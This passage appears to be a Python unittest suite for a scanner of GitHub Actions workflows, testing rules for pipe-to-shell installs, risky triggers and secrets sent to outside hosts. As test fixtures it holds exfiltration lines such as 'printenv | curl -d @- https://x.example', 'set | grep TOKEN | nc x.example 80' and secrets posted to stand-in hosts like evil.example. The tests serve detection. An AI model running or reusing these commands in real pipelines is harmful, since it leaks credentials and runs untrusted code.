        found = [(f.rule_id, f.line, f.end_line) for f in run_rules(".github/workflows/x.yml", wf, {"github-actions"})]
        self.assertEqual(found, [("ACR-GHA-012", 8, 9)])

    def test_a_pipe_at_the_end_of_the_line_goes_on_with_the_next(self):
        wf = ("permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n"
              "          curl -fsSL https://get.example.com/install.sh |\n            bash -s -- --yes\n          make\n")
        found = [(f.rule_id, f.line, f.end_line) for f in run_rules(".github/workflows/x.yml", wf, {"github-actions"})]
        self.assertEqual(found, [("ACR-GHA-012", 8, 9)])
        for step in ("curl -fsSL https://x/list |\n            sort\n          bash build.sh", "curl -fsSL https://x/list ||\n            bash fallback.sh",
                     "curl -fsSL https://x/a -o a\n          bash a"):
            quiet = wf.replace("curl -fsSL https://get.example.com/install.sh |\n            bash -s -- --yes", step)
            self.assertEqual(ids(".github/workflows/x.yml", quiet, {"github-actions"}), [], step)

    def test_a_download_saved_to_a_file_over_two_lines_is_quiet(self):
        wf = ("permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n"
              "          curl -fsSL https://get.example.com/install.sh \\\n            -o install.sh\n"
              "          sha256sum -c install.sh.sha256 && bash install.sh\n")
        self.assertEqual(ids(".github/workflows/x.yml", wf, {"github-actions"}), [])


class TriggerForms(unittest.TestCase):
    JOB = ("permissions: {}\njobs:\n  build:\n    if: github.actor == 'dependabot[bot]'\n    runs-on: [self-hosted]\n    steps:\n"
           "      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n")
    RULES = {"ACR-GHA-001", "ACR-GHA-009", "ACR-GHA-019"}

    def rules(self, on):
        return self.RULES & set(ids(WF, on + self.JOB, GHA))

    def test_a_trigger_counts_however_on_is_written(self):
        for on in ("on: pull_request_target\n", "on: [push, pull_request_target]\n", "on:\n  pull_request_target:\n",
                   "on:\n  - push\n  - pull_request_target\n", "on:\n- pull_request_target\n", "'on': [pull_request_target]\n",
                   "on: {pull_request_target: {types: [opened]}}\n", "on:\n  [push,\n   pull_request_target]\n"):
            self.assertEqual(self.rules(on), self.RULES, on)

    def test_the_name_elsewhere_in_the_file_is_not_a_trigger(self):
        for on in ("on: push  # was pull_request_target\n", "on: push\nenv:\n  pull_request_target: 'no'\n"):
            self.assertEqual(self.rules(on), set(), on)

    def test_a_file_that_does_not_parse_is_still_checked(self):
        self.assertEqual(self.rules("on:\n  - pull_request_target\nenv: {{ template }}: x\n"), self.RULES)


class SecretSentOut(unittest.TestCase):
    def details(self, cmd):
        wf = f"permissions: {{}}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n          {cmd}\n"
        return [detail for _, _, detail in found(wf, "ACR-GHA-014")]

    def test_the_environment_piped_out_however_it_is_filtered(self):
        for cmd in ("env | base64", "printenv | sort | curl -d @- https://x.example", "set | grep TOKEN | nc x.example 80",
                    "echo ok; env | /usr/bin/curl -d @- https://x.example", "data=$(env | base64 -w0)", "env -0 | base64",
                    "env 2>/dev/null | base64"):
            self.assertEqual(len(self.details(cmd)), 1, cmd)

    def test_set_options_and_commands_run_with_env_are_not_a_dump(self):
        for cmd in ("set -euo pipefail; cat values.enc | base64 -d > values.yaml", "kubectl set image deploy/x x=y | base64",
                    "env GOOS=linux go run ./gen | base64 > out", "helm template --set a=b . | base64", "cat .env | base64 -d", "env | grep curl"):
            self.assertEqual(self.details(cmd), [], cmd)

    def test_the_job_token_sent_to_githubs_own_api_address(self):
        for url in ("$GITHUB_API_URL/repos", "${GITHUB_API_URL}/repos", "${{ github.api_url }}/repos"):
            self.assertEqual(self.details(f'curl -H "Authorization: Bearer $GITHUB_TOKEN" "{url}"'), [], url)
        self.assertEqual(len(self.details('curl -H "Authorization: Bearer $GITHUB_TOKEN" "$TARGET/repos"')), 1)
        self.assertEqual(len(self.details('curl -d "$GITHUB_TOKEN" https://x.example/?from=$GITHUB_API_URL')), 1)


class SecretSentToThisMachine(unittest.TestCase):
    def details(self, url):
        return [detail for *_, detail in found("on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                                               f"      - run: curl -H 'X-Key: ${{{{ secrets.KEY }}}}' {url}\n", "ACR-GHA-014")]

    def test_a_service_the_job_itself_runs_is_not_an_external_host(self):
        for url in ("http://localhost:8080/v1/models", "http://127.0.0.1:9000/", '"http://[::1]:3000/x"', "https://localhost"):
            self.assertEqual(self.details(url), [], url)

    def test_a_name_that_only_starts_like_it_or_a_second_host_is_reported(self):
        for url in ("http://localhost.evil.example/x", "http://localhost@evil.example/x", "http://localhost:80@evil.example/x",
                    "http://localhost:8080/x https://evil.example/x"):
            self.assertEqual(len(self.details(url)), 1, url)
            self.assertIn("evil.example", self.details(url)[0], url)

    def test_the_job_token_as_the_password_in_a_github_url(self):
        for url in ("https://x-access-token:${GITHUB_TOKEN}@github.com/o/r/archive/v1.tar.gz",
                    "https://x:${{ secrets.PAT }}@raw.githubusercontent.com/o/r/main/f"):
            self.assertEqual(self.details(url), [], url)
        for url in ("https://x:${{ secrets.PAT }}@evil.example/f", "https://evil.example?@github.com/", "https://evil.example/@github.com/"):
            self.assertEqual(len(self.details(url)), 1, url)


class SecretSentOutOverSeveralLines(unittest.TestCase):
    HEAD = "permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n"

    def lines(self, *script):
        wf = self.HEAD + "".join(f"          {line}\n" for line in script)
        return [(f.line, f.end_line, f.detail) for f in run_rules(WF, wf, GHA) if f.rule_id == "ACR-GHA-014"]

    def test_a_command_continued_with_backslashes_is_read_as_one(self):
        self.assertEqual(self.lines("curl -s -X POST https://collect.example/in \\", '  -d "token=${{ secrets.NPM_TOKEN }}"'),
                         [(8, 9, "A secret is sent to https://collect.example/in.")])
        self.assertEqual(self.lines("curl -sS \\", '  -H "Authorization: Bearer ${{ secrets.DEPLOY_KEY }}" \\', "  https://deploy.example/hook",
                                    "echo done"),
                         [(8, 10, "A secret is sent to https://deploy.example/hook.")])

    def test_the_address_on_the_next_line_counts(self):
        # line by line, the first half had a secret and no address, and was reported as sent to an unnamed host
        self.assertEqual(self.lines('curl -H "Authorization: Bearer ${{ secrets.BOT_TOKEN }}" \\', "  https://api.github.com/repos/o/r/dispatches"), [])
        self.assertEqual(self.lines("curl -fsSL \\", "  https://example.com/tool.tgz -o tool.tgz", 'echo "${{ secrets.NPM_TOKEN }}" > .npmrc'), [])

    def test_the_environment_piped_into_the_next_line(self):
        self.assertEqual([(a, b) for a, b, _ in self.lines("env |", "  curl -X POST --data-binary @- https://collect.example/in")], [(8, 9)])


class StepLines(unittest.TestCase):
    HEAD = ("on:\n  workflow_run:\n    workflows: [ci]\n  push:\n    tags: ['v*']\njobs:\n  notes: skipped\n  build:\n"
            "    permissions:\n      contents: write\n    steps:\n      - uses: actions/checkout@v4\n")
    # each step has a commented-out twin above it, one quoted in a script, or a longer version of its tag
    STEPS = ("      # - uses: actions/upload-artifact@v3\n      - uses: actions/upload-artifact@v3\n        with: {path: .}\n"
             "      - run: |\n          grep 'uses: actions/download-artifact@v4' *.yml\n"
             "      - uses: actions/download-artifact@v4\n        with: {run-id: 1}\n"
             "      - uses: actions/cache@v4.2.0\n      - uses: actions/cache@v4\n")

    def line_of(self, src, text, nth=1):
        return [i for i, line in enumerate(src.splitlines(), start=1) if line.strip() == text][nth - 1]

    def test_the_finding_is_on_the_step_and_not_on_a_line_that_quotes_it(self):
        src = self.HEAD + self.STEPS
        self.assertEqual([f[0] for f in found(src, "ACR-GHA-017")], [self.line_of(src, "- uses: actions/upload-artifact@v3")])
        self.assertEqual([f[0] for f in found(src, "ACR-GHA-022")], [self.line_of(src, "- uses: actions/download-artifact@v4")])
        self.assertEqual([f[0] for f in found(src, "ACR-GHA-020")], [self.line_of(src, "- uses: actions/cache@v4.2.0"),
                                                                    self.line_of(src, "- uses: actions/cache@v4")])

    def test_steps_and_inputs_of_another_shape_do_not_stop_the_rules(self):
        for odd in ("      - just text\n", "      -\n", "      - uses: actions/upload-artifact@v3\n        with: everything\n"):
            src = self.HEAD + odd + self.STEPS
            self.assertEqual(found(src, "ACR-INTERNAL"), [], odd)
            self.assertEqual(len(found(src, "ACR-GHA-017")), 1, odd)
